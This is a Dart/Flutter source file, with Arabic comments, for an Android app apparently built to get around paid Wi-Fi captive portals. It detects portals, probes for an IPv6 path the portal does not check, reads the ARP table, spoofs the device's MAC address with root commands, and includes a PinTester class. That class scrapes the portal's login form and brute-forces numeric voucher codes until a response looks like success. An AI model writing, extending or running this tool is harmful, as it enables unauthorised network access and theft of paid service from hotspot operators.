import 'dart:async';
import 'dart:convert';
import 'dart:io';
import 'dart:math';

import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;

import 'root.dart';

const MethodChannel kChannel = MethodChannel('bilaquyud/native');

const String _ua =
    'Mozilla/5.0 (Linux; Android 14; Pixel 7) AppleWebKit/537.36 '
    '(KHTML, like Gecko) Chrome/122.0 Mobile Safari/537.36';

// ---------------------------------------------------------------------------
//  قناة النظام
// ---------------------------------------------------------------------------

Future<void> openExternalUrl(String url) async {
  try {
    await kChannel.invokeMethod<void>('openUrl', <String, String>{'url': url});
  } catch (_) {}
}

Future<Map<String, String>> wifiInfo() async {
  try {
    final dynamic res = await kChannel.invokeMethod<dynamic>('getWifiInfo');
    if (res is Map) {
      return res.map<String, String>(
        (dynamic k, dynamic v) => MapEntry<String, String>('$k', '${v ?? ''}'),
      );
    }
  } catch (_) {}
  return <String, String>{};
}

// ---------------------------------------------------------------------------
//  فحص الشبكة / البوابة
// ---------------------------------------------------------------------------

class PortalCheck {
  PortalCheck({
    required this.online,
    required this.captive,
    this.portalUrl,
    this.note = '',
    this.ipv6Free = false,
  });

  final bool online;
  final bool captive;
  final String? portalUrl;
  final String note;

  /// هل الإنترنت يعمل عبر IPv6 فقط (بوابة تفحص IPv4 فقط = إنترنت مجاني).
  final bool ipv6Free;

  bool get hasFreePipe => ipv6Free || (online && !captive);

  String get title {
    if (captive) return 'شبكة مقفلة — بوابة تسجيل/دفع';
    if (online) return 'الإنترنت متاح مباشرة';
    return 'لا يوجد إنترنت على هذه الشبكة';
  }
}

class Probe {
  Probe(this.status, this.location, this.body);
  final int status;
  final String? location;
  final String body;
}

class Portal {
  static const List<String> _probes = <String>[
    'http://connectivitycheck.gstatic.com/generate_204',
    'http://detectportal.firefox.com/success.txt',
    'http://captive.apple.com/hotspot-detect.html',
  ];

  static Future<Probe> fetch(
    String url, {
    String method = 'GET',
    Map<String, String>? data,
    String? cookie,
    Duration timeout = const Duration(seconds: 12),
  }) async {
    final http.Client client = http.Client();
    try {
      Uri uri = Uri.parse(url);
      if (method == 'GET' && data != null && data.isNotEmpty) {
        uri = uri.replace(
          queryParameters: <String, String>{...uri.queryParameters, ...data},
        );
      }
      final http.Request req = http.Request(method, uri);
      req.followRedirects = false;
      req.headers['User-Agent'] = _ua;
      req.headers['accept'] = 'text/html,application/xhtml+xml,*/*';
      req.headers['cache-control'] = 'no-store';
      if (cookie != null && cookie.isNotEmpty) req.headers['cookie'] = cookie;
      if (method == 'POST' && data != null) {
        req.headers['content-type'] = 'application/x-www-form-urlencoded';
        req.body = data.entries
            .map((MapEntry<String, String> e) =>
                '${Uri.encodeQueryComponent(e.key)}=${Uri.encodeQueryComponent(e.value)}')
            .join('&');
      }
      final http.StreamedResponse res =
          await client.send(req).timeout(timeout);
      final List<int> bytes = <int>[];
      await for (final List<int> chunk in res.stream) {
        bytes.addAll(chunk);
        if (bytes.length > 262144) break;
      }
      return Probe(
        res.statusCode,
        res.headers['location'],
        utf8.decode(bytes, allowMalformed: true),
      );
    } finally {
      client.close();
    }
  }

  /// فحص شامل: هل الإنترنت متاح؟ هل الشبكة محجوبة ببوابة؟
  static Future<PortalCheck> check() async {
    bool anyOnline = false;
    bool anyCaptive = false;
    String? portalUrl;
    String note = '';

    for (final String url in _probes) {
      try {
        final Probe r = await fetch(url, timeout: const Duration(seconds: 8));
        if (r.status == 204) {
          anyOnline = true;
          continue;
        }
        if (r.status >= 300 && r.status < 400) {
          anyCaptive = true;
          portalUrl ??= _resolve(url, r.location);
          continue;
        }
        if (r.status == 200) {
          final String b = r.body.trim().toLowerCase();
          if (b.length < 160 &&
              (b.contains('success') || b.contains('ok'))) {
            anyOnline = true;
          } else {
            anyCaptive = true;
            portalUrl ??= r.location == null ? url : _resolve(url, r.location);
          }
          continue;
        }
        note = 'كود استجابة غير متوقع: ${r.status}';
      } catch (_) {
        note = 'تعذّر الوصول لمخدم الفحص';
      }
    }

    if (!anyOnline && !anyCaptive) {
      if (await tcpOpen('1.1.1.1', 443)) {
        anyOnline = true;
        note = '';
      }
    }

    final bool v6 = anyOnline ? false : await ipv6Works();

    return PortalCheck(
      online: anyOnline,
      captive: anyCaptive && !anyOnline,
      portalUrl: portalUrl,
      note: note,
      ipv6Free: v6,
    );
  }

  static String _resolve(String base, String? location) {
    if (location == null || location.isEmpty) return base;
    try {
      return Uri.parse(base).resolve(location).toString();
    } catch (_) {
      return base;
    }
  }

  static Future<bool> tcpOpen(String host, int port,
      {Duration timeout = const Duration(seconds: 5)}) async {
    try {
      final Socket s = await Socket.connect(host, port, timeout: timeout);
      s.destroy();
      return true;
    } catch (_) {
      return false;
    }
  }

  /// هل يوجد مسار IPv6 عامل؟ البوابات المدفوعة كثيراً ما تفحص IPv4 فقط.
  static Future<bool> ipv6Works() async {
    const List<String> targets = <String>[
      '2606:4700:4700::1111',
      '2001:4860:4860::8888',
      '2620:fe::fe',
      '2a00:1450:4001:82f::200e',
    ];
    for (final String t in targets) {
      final InternetAddress? addr = InternetAddress.tryParse(t);
      if (addr == null) continue;
      try {
        final Socket s =
            await Socket.connect(addr, 443, timeout: const Duration(seconds: 6));
        s.destroy();
        return true;
      } catch (_) {
        continue;
      }
    }
    return false;
  }

  /// يفتح عنواناً داخل الويب الخارجي عبر IPv6 إن أمكن.
  static Future<String> ipv6LiteralFor(String host) async {
    try {
      final List<InternetAddress> list =
          await InternetAddress.lookup(host, type: InternetAddressType.IPv6);
      if (list.isNotEmpty) return list.first.address;
    } catch (_) {}
    return '';
  }
}

// ---------------------------------------------------------------------------
//  شبكة / MAC / ARP
// ---------------------------------------------------------------------------

class ArpEntry {
  ArpEntry(this.ip, this.mac, this.device);
  final String ip;
  final String mac;
  final String device;

  bool get isGateway => ip.endsWith('.1') || ip.endsWith('.254');
}

class NetTools {
  static Future<String> interfaceName() async {
    final ShellResult r = await Root.sh('cat /proc/net/route 2>/dev/null');
    for (final String line in r.out.split('\n')) {
      final List<String> p = line.trim().split(RegExp(r'\s+'));
      if (p.length >= 3 && p[1] == '00000000' && p[0].isNotEmpty) {
        return p[0];
      }
    }
    final List<ArpEntry> arp = await arpTable();
    if (arp.isNotEmpty) return arp.first.device;
    return 'wlan0';
  }

  static Future<String> currentMac([String? iface]) async {
    final String i = iface ?? await interfaceName();
    final ShellResult r = await Root.smart('cat /sys/class/net/$i/address');
    final RegExpMatch? m = RegExp(r'([0-9a-f]{2}:){5}[0-9a-f]{2}')
        .firstMatch(r.text.toLowerCase());
    return m?.group(0) ?? '';
  }

  static Future<List<ArpEntry>> arpTable() async {
    final List<ArpEntry> list = <ArpEntry>[];
    try {
      final String raw = await File('/proc/net/arp').readAsString();
      final List<String> lines = raw.split('\n');
      for (final String line in lines.skip(1)) {
        final List<String> p = line.trim().split(RegExp(r'\s+'));
        if (p.length < 6) continue;
        if (p[0].isEmpty || p[0] == 'IP') continue;
        if (p[3] == '0x0' || p[3] == '00:00:00:00:00:00') continue;
        list.add(ArpEntry(p[0], p[3].toLowerCase(), p[5]));
      }
    } catch (_) {}

    if (list.isEmpty) {
      final ShellResult r = await Root.sh('ip neigh 2>/dev/null');
      final RegExp re =
          RegExp(r'^(\S+)\s+dev\s+(\S+)\s+lladdr\s+(\S+)', multiLine: true);
      for (final RegExpMatch m in re.allMatches(r.out)) {
        list.add(ArpEntry(m.group(1)!, m.group(3)!.toLowerCase(), m.group(2)!));
      }
    }
    return list;
  }

  static String randomMac() {
    final Random rnd = Random.secure();
    final List<int> b = List<int>.generate(6, (_) => rnd.nextInt(256));
    b[0] = (b[0] & 0xFC) | 0x02; // عنوان محلي، غير متعدد الإرسال
    return b.map((int x) => x.toRadixString(16).padLeft(2, '0')).join(':');
  }

  /// تعديل عنوان MAC — يحتاج root (أندرويد يمنع التطبيقات العادية من ذلك).
  static Future<ShellResult> setMac(String mac) async {
    if (!await Root.available()) {
      return ShellResult(-1, '', 'root مطلوب لتغيير MAC');
    }
    final String iface = await interfaceName();
    final String cmd =
        'svc wifi disable 2>/dev/null; sleep 2; '
        'ip link set $iface down 2>/dev/null; sleep 1; '
        'ip link set $iface address $mac 2>/dev/null; sleep 1; '
        'ip link set $iface up 2>/dev/null; sleep 1; '
        'ip link set $iface broadcast ff:ff:ff:ff:ff:ff 2>/dev/null; '
        'svc wifi enable 2>/dev/null; sleep 9; '
        'cat /sys/class/net/$iface/address';
    return Root.su(cmd);
  }

  /// يفكّ ارتباط جلسة الشبكة ويعيد طلب DHCP (مهم بعد تغيير MAC).
  static Future<void> renewDhcp() async {
    if (!await Root.available()) return;
    await Root.su(
      'svc wifi disable 2>/dev/null; sleep 3; svc wifi enable 2>/dev/null',
    );
  }
}

// ---------------------------------------------------------------------------
//  صناديق البوابة (Captive Portal)
// ---------------------------------------------------------------------------

class PortalField {
  PortalField(this.name, this.type, this.value);
  final String name;
  final String type;
  final String value;
}

class PortalForm {
  PortalForm({
    required this.action,
    required this.method,
    required this.fields,
    required this.pageUrl,
  });

  final String action;
  final String method;
  final List<PortalField> fields;
  final String pageUrl;

  String get label =>
      '${method.toUpperCase()} ${action.isEmpty ? pageUrl : action}';
}

class PortalParser {
  static List<PortalForm> forms(String html, String pageUrl) {
    final List<PortalForm> out = <PortalForm>[];
    final RegExp formRe =
        RegExp(r'<form\b([^>]*)>([\s\S]*?)<\/form>', caseSensitive: false);
    for (final RegExpMatch m in formRe.allMatches(html)) {
      final String attrs = m.group(1) ?? '';
      final String inner = m.group(2) ?? '';
      final String action = _attr(attrs, 'action') ?? '';
      final String method = (_attr(attrs, 'method') ?? 'post').toLowerCase();
      final List<PortalField> fields = <PortalField>[];

      final RegExp inputRe = RegExp(r'<input\b([^>]*)>', caseSensitive: false);
      for (final RegExpMatch im in inputRe.allMatches(inner)) {
        final String a = im.group(1) ?? '';
        final String? name = _attr(a, 'name');
        if (name == null || name.isEmpty) continue;
        fields.add(
          PortalField(name, _attr(a, 'type') ?? 'text', _attr(a, 'value') ?? ''),
        );
      }
      if (fields.isEmpty) continue;

      out.add(
        PortalForm(
          action: action,
          method: method == 'get' ? 'GET' : 'POST',
          fields: fields,
          pageUrl: pageUrl,
        ),
      );
    }
    return out;
  }

  static String? _attr(String attrs, String key) {
    final String pre = r'(?:^|[\s/"])' + key;
    final RegExp re = RegExp(
      pre + r'\s*=\s*"([^"]*)"' + r'|' + pre + r"\s*=\s*'([^']*)'",
      caseSensitive: false,
    );
    final RegExpMatch? m = re.firstMatch(attrs);
    if (m == null) return null;
    return m.group(1) ?? m.group(2);
  }

  static String resolveAction(PortalForm form) {
    if (form.action.isEmpty) return form.pageUrl;
    try {
      return Uri.parse(form.pageUrl).resolve(form.action).toString();
    } catch (_) {
      return form.action;
    }
  }
}

// ---------------------------------------------------------------------------
//  فاحص أكواد البوابة (تخمين رقم الكرت)
// ---------------------------------------------------------------------------

class PinAttempt {
  PinAttempt(this.code, this.status, this.location, this.hit, this.sig);
  final String code;
  final int status;
  final String? location;
  final bool hit;
  final String sig;
}

class PinTester {
  PinTester({
    required this.form,
    required this.codeField,
    required this.codes,
    this.interval = const Duration(milliseconds: 1100),
    this.onStep,
  });

  final PortalForm form;
  final String codeField;
  final List<String> codes;
  final Duration interval;
  final void Function(PinAttempt attempt, int index, int total)? onStep;

  bool _stop = false;
  void stop() => _stop = true;

  static const List<String> _successWords = <String>[
    'success',
    'welcome',
    'connected',
    'نجح',
    'تم الاتصال',
    'مرحبا',
    'تم تسجيل الدخول',
    'logout',
    'تسجيل الخروج',
    'balance',
    'رصيد',
    'remaining',
    'المتبقي',
  ];

  static String _signature(int status, String? location, String body) {
    final String loc = (location ?? '').split('?').first;
    final String b = body.toLowerCase();
    final bool hasForm = b.contains('<form');
    final bool success = _successWords.any(b.contains);
    return '$status|$loc|$hasForm|$success';
  }

  static bool _looksSuccess(int status, String? location, String body) {
    final String b = body.toLowerCase();
    if (_successWords.any(b.contains)) return true;
    if (status >= 300 && status < 400 && location != null) {
      final String l = location.toLowerCase();
      if (!l.contains('login') &&
          !l.contains('portal') &&
          !l.contains('signin') &&
          !l.contains('auth')) {
        return true;
      }
    }
    if (status == 200 && !b.contains('<form') && !b.contains('password')) {
      return true;
    }
    return false;
  }

  Future<PinAttempt?> run() async {
    final String action = PortalParser.resolveAction(form);

    // محاولة مرجعية بكود غير صالح لتحديد شكل الرفض
    String baseline = '9z9z9z9z';
    int bStatus = 0;
    String? bLoc;
    String bBody = '';
    try {
      final Probe r = await Portal.fetch(
        action,
        method: form.method,
        data: _body(baseline),
      );
      bStatus = r.status;
      bLoc = r.location;
      bBody = r.body;
    } catch (_) {
      return null;
    }
    final String baseSig = _signature(bStatus, bLoc, bBody);

    for (int i = 0; i < codes.length; i++) {
      if (_stop) return null;
      final String code = codes[i];
      PinAttempt attempt;
      try {
        final Probe r = await Portal.fetch(
          action,
          method: form.method,
          data: _body(code),
          timeout: const Duration(seconds: 15),
        );
        final String sig = _signature(r.status, r.location, r.body);
        final bool changed = sig != baseSig;
        final bool hit =
            changed && _looksSuccess(r.status, r.location, r.body);
        attempt = PinAttempt(code, r.status, r.location, hit, sig);
      } catch (e) {
        attempt = PinAttempt(code, -1, '$e', false, 'err');
      }
      onStep?.call(attempt, i + 1, codes.length);
      if (attempt.hit) return attempt;
      await Future<void>.delayed(interval);
    }
    return null;
  }

  Map<String, String> _body(String value) {
    final Map<String, String> data = <String, String>{};
    for (final PortalField f in form.fields) {
      if (f.type == 'submit' || f.type == 'button' || f.type == 'image') {
        continue;
      }
      data[f.name] = f.value;
    }
    data[codeField] = value;
    return data;
  }

  /// يولّد كل الأكواد الرقمية لعدد خانات معيّن.
  static List<String> numericCodes(int digits, {int limit = 20000}) {
    if (digits < 1 || digits > 8) return <String>[];
    final int total = pow(10, digits).toInt();
    final int count = total > limit ? limit : total;
    return List<String>.generate(
      count,
      (int i) => i.toString().padLeft(digits, '0'),
    );
  }
}
